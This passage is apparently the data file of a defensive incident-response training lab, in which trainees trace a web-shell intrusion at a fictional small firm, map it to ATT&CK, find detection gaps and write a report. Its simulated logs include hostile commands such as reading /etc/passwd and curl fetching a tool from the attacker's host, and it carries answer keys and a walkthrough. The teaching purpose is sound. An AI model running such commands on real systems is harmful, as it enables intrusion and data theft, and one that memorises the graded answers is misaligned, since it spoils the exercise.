01:12",what:"The page /upload.php takes a file from anybody, also a program",src:"web.log",want:"T1190",yes:"A hole in a system that everybody can reach.",no:{T1105:"Something is loaded, that is true. But look at the goal: this is his way in."}},{id:"shell",time:"15 Nov 01:12",what:"The file /img/logo2.php runs every command that stands behind ?c=",src:"web.log, process.csv",want:"T1505.003",yes:"It lies there also tomorrow, and it looks like a picture.",no:{"T1059.004":"Commands run in a Unix shell, right. But the line is about the file that stays on the web server and makes that possible."}},{id:"users",time:"15 Nov 01:13",what:"cat /etc/passwd",src:"process.csv",want:"T1087.001",yes:"The list of all accounts of this server.",no:{"T1003.008":"Close: that is about the password hashes, in /etc/shadow. The file passwd only lists accounts.","T1552.001":"There are no passwords in this file, in spite of its name."}},{id:"tool",time:"15 Nov 01:15",what:"curl loads the program /tmp/.s from 203.0.113.80",src:"process.csv",want:"T1105"},{id:"cron",time:"15 Nov 01:16",what:"A planned job starts /tmp/.s every ten minutes",src:"crontab.txt",want:"T1053.003",no:{"T1053.005":"This is the planner of Windows. How is it called on Linux?"}},{id:"pass",time:"15 Nov 01:21",what:"He reads config.php, and in it stands the password of the account stock",src:"web.log, config.php",want:"T1552.001",yes:"He did not have to guess anything."},{id:"ssh",time:"16 Nov 02:10",what:"From the web server he signs in to the file server, with SSH and this password",src:"process.csv",want:"T1021.004",no:{T1133:"He comes from a server inside to the next one. That is Lateral Movement.",T1078:"He does use a real account, and you can note that as well. But how does he get to the next computer?"}},{id:"pack",time:"16 Nov 02:18",what:"tar packs all orders into /tmp/o.tgz",src:"process.csv",want:"T1560.001"},{id:"out",time:"16 Nov 02:21",what:"The file goes to 203.0.113.80, the same server from which his program came",src:"process.csv",want:"T1041",yes:"The way of the orders is also the way of the loot.",no:{"T1567.002":"It is no public service, but his own server.","T1048.003":"It is the same server that his program uses all the time. Then it is the C2 channel."}}]},chart:{dir:"~/layers",files:[{path:"~/layers/northgate.json",name:"northgate",description:"What the alarms of Northgate notice. Tested on 2 November 2026.",gradient:{colors:["#ffffffff","#8ec843ff"],minValue:0,maxValue:1},techniques:["T1566.001","T1059.001","T1110.001","T1110.003","T1053.005","T1053.003","T1136.001","T1021.001","T1021.004","T1560.001","T1486","T1490"]}]},bench:{cases:[{id:"web",title:"Web server starts a shell",tag:"T1505.003",file:"~/rules/web-shell.yml",logsource:["category: process_creation","product: linux"],when:"15 November, server web",lead:"None of our alarms has noticed the web shell. Write a rule that finds all four commands of the attacker. The shop itself uses a shell to make small pictures, and this is allowed.",fields:["parent","program","command","user","computer"],show:["time","computer","user","parent","program","command"],max:0,group:!1,events:[{time:"01:12:41",computer:"web",user:"www-data",parent:"php-fpm",program:"sh",command:"sh -c id",evil:"a"},{time:"01:13:05",computer:"web",user:"www-data",parent:"php-fpm",program:"sh",command:"sh -c uname -a",evil:"b"},{time:"01:13:30",computer:"web",user:"www-data",parent:"php-fpm",program:"sh",command:"sh -c cat /etc/passwd",evil:"c"},{time:"01:15:12",computer:"web",user:"www-data",parent:"php-fpm",program:"sh",command:"sh -c curl -o /tmp/.s http://203.0.113.80/s",evil:"d"},{time:"03:00:00",computer:"web",user:"root",parent:"cron",program:"sh",command:"sh -c /usr/local/bin/backup.sh"},{time:"06:14:09",computer:"web",user:"www-data",parent:"php-fpm",program:"sh",command:"sh -c /usr/bin/convert ham.jpg -resize 400 small/ham.jpg"},{time:"07:40:31",computer:"web",user:"root",parent:"sshd",program:"bash",command:"-bash"},{time:"09:22:51",computer:"web",user:"www-data",parent:"php-fpm",program:"sh",command:"sh -c /usr/bin/convert box.jpg -resize 400 small/box.jpg"},{time:"10:05:17",computer:"web",user:"root",parent:"bash",program:"systemctl",command:"systemctl status nginx"},{time:"11:48:02",computer:"web",user:"www-data",parent:"php-fpm",program:"sendmail",command:"/usr/sbin/sendmail -t"},{time:"14:31:40",computer:"web",user:"www-data",parent:"php-fpm",program:"sh",command:"sh -c /usr/bin/convert crate.jpg -resize 400 small/crate.jpg"},{time:"18:00:00",computer:"web",user:"root",parent:"cron",program:"sh",command:"sh -c /usr/local/bin/clean.sh"}]}]}},risk:{mail:{external:!0,messages:[{id:"call",name:"Ruth Larkin",addr:"ruth@larkfield.example",ip:"192.0.2.118",date:"Wed 18 Nov 2026 07:10",subject:"We need help, please",why:"This mail is genuine. Alison has called her back.",body:`Hello,

a customer has told us that our orders of the last months can be bought on the internet. We are 25 people, and nobody of us knows about such things.

Our web shop was slow on Sunday, that is all that we have noticed. I have copied everything that I found.

**How did they get in, are they still there, and what do we do first?**

Ruth Larkin, Larkfield Cold Stores`},{id:"alison",name:"Alison Grey",addr:"alison.grey@northgate-foods.example",date:"Wed 18 Nov 2026 12:40",after:"report.ok",subject:"One last question",why:"This is really Alison.",body:`That is a report with which I can go to the management. Ruth has called and said thank you.

One last question, as I ask it everybody after the first case: **what would you do differently next time?**

Alison`,replies:[{id:"nothing",label:"Nothing, it went well",text:"Nothing. It went well.",then:"Alison: It did go well. But there is always something. Think about it once more."},{id:"early",label:"Ask earlier, and write down from the beginning",text:"I would write down times from the first minute, and ask you earlier when I am stuck. For the third step I looked for half an hour in the wrong log.",then:"Alison: That is the answer that I hoped for. See you tomorrow, at six."},{id:"all",label:"Everything, I was too slow",text:"Everything. I was much too slow.",then:"Alison: No. You were careful. Tell me one thing, not everything."}]}]},dossier:{title:"What follows from it?",judge:"Your recommendation",empty:"Choose a question.",items:[{id:"first",name:"What first?",sub:"The question of Ruth",tabs:[{t:"The state",body:"- `/img/logo2.php` is still on the web server\n- the planned job still starts `/tmp/.s` every ten minutes\n- the password of `stock` is known to him\n- the page `/upload.php` still takes files from everybody"}],ask:[{id:"d",label:"What does Larkfield do first?",options:["Delete logo2.php, then go on as before","Take the web server off the network, save its disk, and lock the account stock","Restart both servers","Write to all customers that everything is safe again"],want:["Take the web server off the network, save its disk, and lock the account stock"],yes:"First cut him off on both ways, and keep the evidence. Cleaning comes afterwards.",no:"On how many ways can he come back at this moment?"}]},{id:"repair",name:"What would have stopped it?",sub:"The first real step",tabs:[{t:"The door",body:"`/upload.php` took a file with the ending `.php` from somebody who had not signed in, and put it into a folder in which the web server runs programs."}],ask:[{id:"d",label:"Which measure is right at this door?",options:["A longer password for the shop","Only signed-in users may upload, only pictures are taken, and nothing runs in the picture folder","A second internet line","More memory for the web server"],want:["Only signed-in users may upload, only pictures are taken, and nothing runs in the picture folder"],yes:"Three small walls at the same place. In ATT&CK this belongs to T1190, in the CIS Controls to number 16.",no:"What exactly was allowed at this page that should not have been?"}]},{id:"csf",name:"Where was the largest hole?",sub:"For the management, in one word of the CSF",tabs:[{t:"Facts",body:`- He was there for 25 hours before he took the data
- During this time, his program asked his server for orders every ten minutes
- No alarm, no look into the logs
- The customer noticed it, not the company`}],ask:[{id:"d",label:"Which function was missing the most?",options:["Govern","Identify","Detect","Recover"],want:["Detect"],yes:"25 hours are a lot of time, if somebody looks. DE.CM, Continuous Monitoring.",no:"He was there for a day. What did nobody do during this time?"}]},{id:"warn",name:"What do we tell the others?",sub:"Three drafts for the association",tabs:[{t:"Drafts",body:`A: "Block 203.0.113.80."

B: "Somebody looks for upload pages without a sign-in, leaves a small PHP file in the picture folder, and a cron job every ten minutes. Look for a web server that starts a shell. Seen on 14 to 16 November with 203.0.113.80."

C: "Larkfield has been hacked because they did not look after their website."`}],ask:[{id:"d",label:"Which draft goes out as TLP:GREEN?",options:["A","B","C"],want:["B"],yes:"The way of working at the top of the pyramid, the address with its date, and no name of the victim.",no:{A:"He changes the address in five minutes. What will still be true next month?",C:"This helps nobody, and it names the victim. The next one will not ask for help."}}]}]}}},report:{title:"Report for Larkfield and Northgate",intro:"One page, so that Ruth and the management can decide. Take everything from your table and the logs.",fields:[{label:"How did he get in?",options:["With an infected mail to Ruth","Through an upload page that took programs from everybody","With a guessed password at the web server"],accept:["Through an upload page that took programs from everybody"],wrong:"Look at the second line of your table."},{label:"Which file was his back door?",placeholder:"File name",accept:["logo2.php","/img/logo2.php"],wrong:"It lies in the picture folder, and it is no picture."},{label:"Whose password did he find in config.php?",placeholder:"Account",accept:["stock"],wrong:"Read the file config.php."},{label:"Between his first command and the theft lay how many full hours?",placeholder:"Hours",accept:["25","25 hours"],wrong:"From 15 November 01:12 to 16 November 02:21."},{label:"How many of his ten steps would the alarms of Northgate have noticed?",placeholder:"Number",accept:["3","three"],wrong:"Ten steps, minus the gaps on your map."},{label:"Who was it?",options:["The same group as at Calder Marine","Not known. The same server was seen at Moorfield Crane Hire","A state"],accept:["Not known. The same server was seen at Moorfield Crane Hire"],wrong:"What do you know, and what not? Which report shares an address with this case?"}],success:'Alison reads it twice and signs it. "Clear, complete, and nobody is blamed. This goes out at noon."'},checks:[{id:"call",title:"Read the mail of Larkfield. Then find out in `~/case/web.log`: from which address did somebody ask for `/backup.zip`?",type:"answer_submitted",prompt:"IP address",accept:["192.0.2.201"],see:{t:"Reading a web log",id:"s-reading-a-web-log"},near:[{k:"ans",v:"203.0.113.80",html:"This address comes later, when he loads his program. Who asked for /backup.zip?"},{k:"prog",name:"grep"}],hints:["Open the Mailbox, then <code>cat ~/case/README</code>.","<code>grep &#39;/backup.zip&#39; ~/case/web.log</code>","The first field of the line is the address: <strong>192.0.2.201</strong>."],learnHtml:"Ruth Larkin has three questions, and no idea of technique. Read her mail first, so that you know for whom you work. Then begin at the edge of the network: the web server. Somebody looked for forgotten files there. A backup that lies around would be a present for him.",answer:{v:"192.0.2.201"},titleHtml:"Read the mail of Larkfield. Then find out in <code>~/case/web.log</code>: from which address did somebody ask for <code>/backup.zip</code>?"},{id:"shell",title:"A few hours later he came back. Which file on the web server runs his commands?",type:"answer_submitted",prompt:"File name",accept:["logo2.php","/img/logo2.php"],see:{t:"Reading a web log",id:"s-reading-a-web-log"},near:[{k:"ans",v:"upload.php",html:"This is the page through which the file came in. What did he call afterwards?"},{k:"ans",v:"logo.png",html:"This is the real picture of the shop."},{k:"prog",name:"grep"}],hints:["<code>grep &#39;192.0.2.201&#39; ~/case/web.log</code> shows everything he did.","After the POST he always asks for the same file, with something behind <code>?c=</code>.","The file is <strong>logo2.php</strong>. It lies between the pictures, but a picture does not end in .php."],learnHtml:"On the evening he only looked. One of his 14 requests got the answer 200: the page for uploads exists. Three hours later he is back. Follow his address through the log and see what he does with this page, and what comes after it.",answer:{v:"logo2.php"},titleHtml:"A few hours later he came back. Which file on the web server runs his commands?"},{id:"map1",title:"Map how he got in: the first three lines of the **Mapping Table**",type:"simulated_state",condition:"map.scan == ok && map.hole == ok && map.shell == ok",see:{t:"The way through a case",id:"s-the-way-through-a-case"},near:[{k:"if",cond:"map.scan == ok && map.hole == ok",html:"Two are right. The third one: a small file on the web server that runs commands."},{k:"if",cond:"map.scan == ok",html:"The first one is right. Now the way in: a public application with a hole."}],hints:["A list of names, tried one after the other: look under Reconnaissance, Active Scanning.","For the hole in a public website there is one technique in Initial Access. For the file that stays, search for <code>shell</code>.","<code>T1595.003</code> (or <code>.002</code>), <code>T1190</code> and <code>T1505.003</code>."],learnHtml:"Now give these three steps their numbers. Ask for the goal each time. First he is still outside and only looks. Then he uses a hole. Then something stays on the server.",answer:{steps:["<code>T1595.003</code> (or <code>.002</code>), <code>T1190</code> and <code>T1505.003</code>."]},titleHtml:"Map how he got in: the first three lines of the <strong>Mapping Table</strong>"},{id:"map2",title:"Map how he looked around and settled in: lines four to seven",type:"simulated_state",condition:"map.users == ok && map.tool == ok && map.cron == ok && map.pass == ok",see:{t:"Reading the programs",id:"s-reading-the-programs"},near:[{k:"if",cond:"map.pass == no || map.pass == tactic",html:"He did not guess and did not read any memory. The password stood in a file: search for <code>credentials in files</code>."},{k:"if",cond:"map.users == ok && map.tool == ok",html:"Good. Now the planner of Linux, and the password in the file."}],hints:["/etc/passwd lists accounts. It has no passwords in it, in spite of its name.","The planner of Linux is called cron. And the password lies in a file, in clear text.","<code>T1087.001</code>, <code>T1105</code>, <code>T1053.003</code> and <code>T1552.001</code>."],learnHtml:"He is on the web server, and works quickly: less than ten minutes for four things. He looks around, brings his own tool, makes sure that it starts again and again, and finds a password. Compare <code>web.log</code>, <code>process.csv</code> and <code>crontab.txt</code>.",answer:{steps:["<code>T1087.001</code>, <code>T1105</code>, <code>T1053.003</code> and <code>T1552.001</code>."]},titleHtml:"Map how he looked around and settled in: lines four to seven"},{id:"map3",title:"Map the way to the data: the last three lines",type:"simulated_state",condition:"map.ssh == ok && map.pack == ok && map.out == ok",see:{t:"From one server to the next one",id:"s-from-one-server-to-the-next-one"},near:[{k:"if",cond:"map.out == no || map.out == tactic",html:"Is it a public storage service, or his own server? Compare the addresses."},{k:"if",cond:"map.ssh == ok && map.pack == ok",html:"Now the last line. Where did you see this address before?"}],hints:["From one computer inside to the next one: Lateral Movement.","Compare the address of the upload with the address from which <code>/tmp/.s</code> came.","<code>T1021.004</code>, <code>T1560.001</code> and <code>T1041</code>."],learnHtml:"A day later, at two in the morning, he goes on. With the password from config.php he gets to the server that he wanted from the beginning. The last three lines are the way to the data and out of the house.",answer:{steps:["<code>T1021.004</code>, <code>T1560.001</code> and <code>T1041</code>."]},titleHtml:"Map the way to the data: the last three lines"},{id:"layer",title:"Make a layer from your table, and open it in the **Coverage Map** together with the alarms of Northgate",detail:"`~/layers/larkfield.json` and `~/layers/northgate.json`",type:"simulated_state",condition:"map.layer == 10 && chart.layers >= 2",see:{t:"The way through a case",id:"s-the-way-through-a-case"},near:[{k:"if",cond:"map.layer >= 1 && map.layer < 10",html:"The layer was made before the table was finished. Press the button once more."},{k:"if",cond:"map.layer == 10",html:"The layer is there. Now open both files in the Coverage Map."}],hints:["In the Mapping Table, press <code>Make a layer from it</code>.","In the Coverage Map, open the panel <code>Open Existing Layer</code>. There are two files now.","Open <code>larkfield.json</code>, then a new tab, then <code>northgate.json</code>."],learnHtml:"Now comes the part for which Alison gave you this case. Larkfield is a supplier, and Northgate also has a web shop. Would you have noticed the same attack? Put both sheets on the map: what he did, and what your alarms see.",answer:{steps:["Open <code>larkfield.json</code>, then a new tab, then <code>northgate.json</code>."]},titleHtml:"Make a layer from your table, and open it in the <strong>Coverage Map</strong> together with the alarms of Northgate",detailHtml:"<code>~/layers/larkfield.json</code> and <code>~/layers/northgate.json</code>"},{id:"gaps",title:"Create the layer `gaps`: everything that he did, and that Northgate would not notice",type:"simulated_state",condition:"chart.name == gaps && chart.ones ~ /T1041.*T1087\\.001.*T1105.*T1190.*T1505\\.003.*T1552\\.001.*T1595/ && !chart.ones ~ /T1053\\.003|T1021\\.004|T1560\\.001|T1486/",see:{t:"The way through a case",id:"s-the-way-through-a-case"},near:[{k:"if",cond:"chart.name == gaps",html:"The name is right. But the fields are not. Which letter belongs to larkfield?"},{k:"if",cond:"chart.layers >= 2",html:"Both are open. Give the new layer the name gaps."}],hints:["New tab, <code>Create Layer from Other Layers</code>.","Look at the letters of the two layers. You need: done, and not noticed.","Name <code>gaps</code>, expression <code>a and not b</code>, if a is larkfield. Otherwise <code>b and not a</code>."],learnHtml:"You know this step from lab 5. One layer shows what he did, the other one what you notice. Take one away from the other, and what remains is the list of your homework.",answer:{steps:["Name <code>gaps</code>, expression <code>a and not b</code>, if a is larkfield.","Otherwise <code>b and not a</code>."]},titleHtml:"Create the layer <code>gaps</code>: everything that he did, and that Northgate would not notice"},{id:"many",title:"How many gaps are there?",type:"answer_submitted",prompt:"Number",accept:["7","seven"],see:{t:"The way through a case",id:"s-the-way-through-a-case"},near:[{k:"ans",v:"10",html:"These are all steps. How many of them would Northgate not notice?"},{k:"ans",v:"3",html:"These are the ones that you would notice."},{k:"prog",name:"jq"}],hints:["The new layer also has entries with the score 0. Do not count these.","Save the layer, then <code>jq &#39;[.techniques[] | select(.score == 1)] | length&#39; ~/layers/gaps.json</code>","<strong>7</strong> of 10. Northgate would have noticed the cron job, the SSH sign-in and the archive."],learnHtml:"Count them. Alison will ask for the number, and it also belongs in the report. In the picture some of them are folded in, so better count in the file, or read the line at the bottom right and think.",answer:{v:"7"},titleHtml:"How many gaps are there?"},{id:"rule",title:"Close one of them. **Rule Bench**: find all four commands of the web shell, without a false alarm",type:"simulated_state",condition:"rule.web == ok",see:{t:"Reading the programs",id:"s-reading-the-programs"},near:[{k:"if",cond:"rule.web.missed > 0",html:"At least one command is not found. Is a line too narrow? He will use other commands tomorrow."},{k:"if",cond:"rule.web.false > 0",html:"The attack is found. What do the yellow lines have in common?"}],hints:["What do all four red commands have in common? Look at parent and program.","<code>parent is php-fpm</code> and <code>program is sh</code>. Then look at the yellow lines.","Exception: <code>command contains /usr/bin/convert</code>. Then run the rule."],learnHtml:"Seven gaps, and time for one. The web shell is a good choice: it stands at the beginning, and nearly all attackers of websites use one. Write the rule. But the shop itself also starts a shell now and then, for a harmless reason.",answer:{steps:["Exception: <code>command contains /usr/bin/convert</code>.","Then run the rule."]},titleHtml:"Close one of them. <strong>Rule Bench</strong>: find all four commands of the web shell, without a false alarm"},{id:"pivot",title:"The association has collected three other cases in `~/association`. In which one was the same server used?",type:"answer_submitted",prompt:"Company",accept:["moorfield","moorfield crane hire"],see:{t:"The way through a case",id:"s-the-way-through-a-case"},near:[{k:"ans",v:"calder",html:"There stands 203.0.113.50. Look at the last number."},{k:"ans",v:"calder marine",html:"There stands 203.0.113.50. Look at the last number."},{k:"ans",v:"tidewell",html:"Only curl is the same there, and everybody has curl."},{k:"prog",name:"grep"}],hints:["<code>grep</code> with <code>-l</code> shows the files in which something stands.","<code>grep -l 203.0.113.80 ~/association/*.txt</code>","<strong>Moorfield Crane Hire</strong>. And look at the capability there: a small file in the picture folder, a job every ten minutes."],learnHtml:"One more question before you write: does this case stand alone? The association has three reports. Take the trace that is rarest: his server. A tool such as curl would connect you with half of the world.",answer:{v:"moorfield"},titleHtml:"The association has collected three other cases in <code>~/association</code>. In which one was the same server used?"},{id:"advice",title:"Answer Ruth and the others: four decisions in **What follows from it?**",type:"simulated_state",condition:"case.solved == 4",see:{t:"Cutting him off",id:"s-cutting-him-off"},near:[{k:"if",cond:"case.solved == 3",html:"Three are right. One is left."},{k:"if",cond:"case.first == open",html:"What about the planned job, and the password of stock?"}],hints:["On how many ways can he still come back? A deleted file closes only one of them.","For the door, take the answer with several walls. For the CSF: what did nobody do for 25 hours? For the warning: what will still be true next month?","Take the server off the network, save its disk, lock the account. Only signed-in users, only pictures, nothing runs. <code>Detect</code>. Draft <code>B</code>."],learnHtml:"Ruth wants to know what she shall do now. The management wants one word. And the other members want to know what to look for. Four decisions, and for each of them you have learned something in this module.",answer:{steps:["Take the server off the network, save its disk, lock the account.","Only signed-in users, only pictures, nothing runs.","<code>Detect</code>.","Draft <code>B</code>."]},titleHtml:"Answer Ruth and the others: four decisions in <strong>What follows from it?</strong>"},{id:"report",title:"Write the **Incident Report**",type:"simulated_state",condition:"report.ok",see:{t:"Handing over",id:"s-handing-over"},near:[{k:"if",cond:"case.solved == 4",html:"Look into your table for the times, and into the map for the number."}],hints:["The times: first command on 15 November at 01:12, theft on 16 November at 02:21.","Ten steps minus the gaps are the ones that would have been noticed.","Upload page. <code>logo2.php</code>. <code>stock</code>. <code>25</code> hours. <code>3</code>. Not known, the same server was seen at Moorfield Crane Hire."],learnHtml:"Now bring everything together on one page. You have the table, the times, the gaps and the other case. Take care with the last field: there it shows whether somebody can live with &quot;not known&quot;.",answer:{steps:["Upload page.","<code>logo2.php</code>.","<code>stock</code>.","<code>25</code> hours.","<code>3</code>.","Not known, the same server was seen at Moorfield Crane Hire."]},titleHtml:"Write the <strong>Incident Report</strong>"},{id:"end",title:"Alison has one last question. Answer her in the **Mailbox**",type:"simulated_state",condition:"mail.alison.reply == early",see:{t:"Handing over",id:"s-handing-over"},near:[{k:"if",cond:"mail.alison.reply == nothing",html:"There is always something. Choose again."},{k:"if",cond:"mail.alison.reply == all",html:"One thing, not everything. Choose again."}],hints:["Her mail came after the report.","&quot;Nothing&quot; and &quot;everything&quot; are no answers. Find one thing.","<code>Ask earlier, and write down from the beginning</code>"],learnHtml:"The report is on its way, and Ruth has said thank you. Then Alison asks a small question that she asks everybody. There is no trick in it. But the answer tells her whether you will be better in the next case than in this one.",answer:{steps:["<code>Ask earlier, and write down from the beginning</code>"]},titleHtml:"Alison has one last question. Answer her in the <strong>Mailbox</strong>"}],flags:[],quiz:[{id:"q1",prompt:"A web server starts `sh`. When is this an alarm?",options:["Always, a web server never needs a shell","Never, that is normal on Linux","When the command is not one of the few that the website needs","Only at night, because websites do not work with pictures then"],correct:2,explanation:"Some websites use small programs, for example for pictures. A narrow exception for these, and everything else is worth a look.",promptHtml:"A web server starts <code>sh</code>. When is this an alarm?",optionsHtml:["Always, a web server never needs a shell","Never, that is normal on Linux","When the command is not one of the few that the website needs","Only at night, because websites do not work with pictures then"],explHtml:"Some websites use small programs, for example for pictures. A narrow exception for these, and everything else is worth a look."},{id:"q2",prompt:"He got the password of `stock` out of `config.php`. Which measure is the best one?",options:["Hide the file in another folder","The web server gets only the rights that it needs","Write the password backwards","Change the password every month, and send it to everybody by mail"],correct:1,explanation:"The web server needed to read orders, not to sign in to the file server. Least privilege would have ended the case here.",promptHtml:"He got the password of <code>stock</code> out of <code>config.php</code>. Which measure is the best one?",optionsHtml:["Hide the file in another folder","The web server gets only the rights that it needs","Write the password backwards","Change the password every month, and send it to everybody by mail"],explHtml:"The web server needed to read orders, not to sign in to the file server. Least privilege would have ended the case here."},{id:"q3",prompt:"Why do you compare your layer with the alarms of Northgate, and not only with those of Larkfield?",options:["Because the colours look better that way","Because Larkfield has no computers","Because the same thing could happen to Northgate tomorrow","Because ATT&CK belongs to large companies"],correct:2,explanation:"A case at somebody else is the cheapest lesson: you see your own gaps before they cost you anything.",promptHtml:"Why do you compare your layer with the alarms of Northgate, and not only with those of Larkfield?",optionsHtml:["Because the colours look better that way","Because Larkfield has no computers","Because the same thing could happen to Northgate tomorrow","Because ATT&amp;CK belongs to large companies"],explHtml:"A case at somebody else is the cheapest lesson: you see your own gaps before they cost you anything."},{id:"q4",prompt:"Which part of your report will still be useful in a year?",options:["The way in which he works","The hour at which he came","The hash of the program","The address 203.0.113.80"],correct:0,explanation:"The top of the Pyramid of Pain. Addresses and hashes are useful for days or weeks.",promptHtml:"Which part of your report will still be useful in a year?",optionsHtml:["The way in which he works","The hour at which he came","The hash of the program","The address 203.0.113.80"],explHtml:"The top of the Pyramid of Pain. Addresses and hashes are useful for days or weeks."},{id:"q5",prompt:"Which order makes sense after such an attack?",options:["Contain, save evidence, clean, repair the cause, learn","Learn, clean, contain","Clean, inform, contain, learn","Restore everything from the backup at once, and leave the door as it was"],correct:0,explanation:"Whoever cleans first loses the evidence. Whoever forgets the cause gets a visit again next week.",promptHtml:"Which order makes sense after such an attack?",optionsHtml:["Contain, save evidence, clean, repair the cause, learn","Learn, clean, contain","Clean, inform, contain, learn","Restore everything from the backup at once, and leave the door as it was"],explHtml:"Whoever cleans first loses the evidence. Whoever forgets the cause gets a visit again next week."}],groups:[{title:"The way in",checks:["call","shell","map1"]},{title:"On the server",checks:["map2","map3"]},{title:"What about us?",checks:["layer","gaps","many","rule"]},{title:"Hand it over",checks:["pivot","advice","report","end"]}],walk:`<ol>
<li><code>grep &#39;/backup.zip&#39; ~/case/web.log</code>: 192.0.2.201.</li>
<li><code>grep &#39;192.0.2.201&#39; ~/case/web.log</code>: POST to /upload.php, then /img/logo2.php?c=...</li>
<li>T1595.003, T1190, T1505.003.</li>
<li>T1087.001, T1105, T1053.003, T1552.001.</li>
<li>T1021.004, T1560.001, T1041.</li>
<li>Mapping Table: <code>Make a layer from it</code>. Coverage Map: open both layers.</li>
<li><code>a and not b</code>, if a is larkfield. Name: gaps.</li>
<li>7 gaps. The three others are Cron, SSH and Archive via Utility.</li>
<li><code>parent is php-fpm</code>, <code>program is sh</code>, but not <code>command contains /usr/bin/convert</code>.</li>
<li><code>grep -l 203.0.113.80 ~/association/*.txt</code>: Moorfield Crane Hire.</li>
<li>Cut off and save. Three walls at the upload. Detect. Draft B.</li>
<li>Upload page, logo2.php, stock, 25 hours, 3 of 10, not known.</li>
<li>Ask earlier, and write down from the beginning.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>To bring the tools of this module together in one case</li>
<li>To follow an attack on a web server from the first request to the theft</li>
<li>To learn something for your own company from the case of somebody else</li>
<li>To finish: with a report, a warning and one honest sentence</li>
</ul>
<p>This is the last lab of the module. There is little new here. This page is a map for the case, and a place to look things up.</p>
<p>The trial week is a story of its own. Do not compare its dates with the interview in the lab before.</p>
<h2 id="s-the-way-through-a-case">The way through a case</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>Tool</th>
<th>From lab</th>
</tr>
</thead>
<tbody><tr>
<td>1. What happened, and in which order?</td>
<td>Logs, <code>grep</code>, times</td>
<td>2</td>
</tr>
<tr>
<td>2. What exactly did he do?</td>
<td>Mapping Table, ATT&amp;CK</td>
<td>3, 4</td>
</tr>
<tr>
<td>3. Would we have noticed it?</td>
<td>Two layers, <code>a and not b</code></td>
<td>5</td>
</tr>
<tr>
<td>4. How do we notice it next time?</td>
<td>Rule Bench</td>
<td>6</td>
</tr>
<tr>
<td>5. Does it belong to other cases?</td>
<td>Pivot on rare traces</td>
<td>7</td>
</tr>
<tr>
<td>6. What was missing in the company?</td>
<td>CSF and CIS Controls</td>
<td>8, 9</td>
</tr>
<tr>
<td>7. Who must know what?</td>
<td>Report, defanging, TLP</td>
<td>10</td>
</tr>
</tbody></table></div>
<p>You may go back at any time. Most investigations do not run in a straight line.</p>
<h2 id="s-reading-a-web-log">Reading a web log</h2>
<p>A web server writes one line per request: address, time, method, page, status, size.</p>
<pre><code>grep &#39; 404 &#39; ~/case/web.log | awk &#39;{print $1}&#39; | sort | uniq -c        who asks for pages that do not exist?
grep &#39;192.0.2.10&#39; ~/case/web.log                                       everything from one address
grep POST ~/case/web.log                                               who sent something?
</code></pre>
<ul>
<li>Many <strong>404</strong> in a few seconds: somebody has a list of names and tries them. In the list of ATT&amp;CK this is Wordlist Scanning, T1595.003.</li>
<li><strong>POST</strong> to an upload page: something was sent to the server.</li>
<li><strong>?c=</strong> or similar behind a page, with a command: a <strong>web shell</strong>. This is a small file on the web server that runs commands for everybody who knows its address. In an address, a space is written as <code>+</code> or <code>%20</code>.</li>
</ul>
<h2 id="s-reading-the-programs">Reading the programs</h2>
<p><code>process.csv</code> has time, computer, user, parent and command. A web shop runs as a user of its own, here <code>www-data</code>. Its programs are started by <strong>php-fpm</strong>, the part that runs PHP.</p>
<p>A web server that starts a shell is always worth a look. But some shops do it for good reasons, for example to make pictures smaller. You need a rule with a narrow exception, as in lab 6.</p>
<p>The user <code>www-data</code> normally has no planned jobs. If one appears, somebody has put it there.</p>
<h2 id="s-from-one-server-to-the-next-one">From one server to the next one</h2>
<p>A password in a file of the website is a present. Whoever can read the file can go wherever the password fits. For ATT&amp;CK these are two steps: he <em>finds</em> the password (Credentials In Files), and he <em>uses</em> it, to sign in to the next server (Remote Services: SSH).</p>
<p>And look at the addresses at the end. If the loot goes to the same server from which his program came and gets its orders, it is <strong>Exfiltration Over C2 Channel</strong>, not a storage service.</p>
<h2 id="s-cutting-him-off">Cutting him off</h2>
<p>Before anybody cleans: on how many ways can he still come back? List all of them. In this case there are four: the file, the job, the password and the open page. First cut off the connection, then save the evidence, then clean, then repair the cause.</p>
<p>At the cause, several small walls are better than one:</p>
<ul>
<li>Who may upload? Only people who are signed in.</li>
<li>What may be uploaded? Only pictures, checked by their content and not by the name.</li>
<li>What can run there? In a folder for pictures: nothing.</li>
</ul>
<h2 id="s-handing-over">Handing over</h2>
<p>Write for people who were not there. One page at the front, the table behind it, the addresses defanged. Say what you know, what you conclude, and what you do not know.</p>
<p>Do not name the victim in a warning to others, and do not blame. The next company that needs help must have the courage to call.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://attack.mitre.org/techniques/T1505/003/" target="_blank" rel="noopener noreferrer">ATT&amp;CK T1505.003: Web Shell</a></li>
<li><a href="https://media.defense.gov/2020/Jun/09/2002313081/-1/-1/0/CSI-DETECT-AND-PREVENT-WEB-SHELL-MALWARE-20200422.PDF" target="_blank" rel="noopener noreferrer">NSA and ASD: Detect and prevent web shell malware (PDF)</a></li>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">OWASP: File Upload Cheat Sheet</a></li>
</ul>
`,module:"24-frameworks"}]};export{o as default};
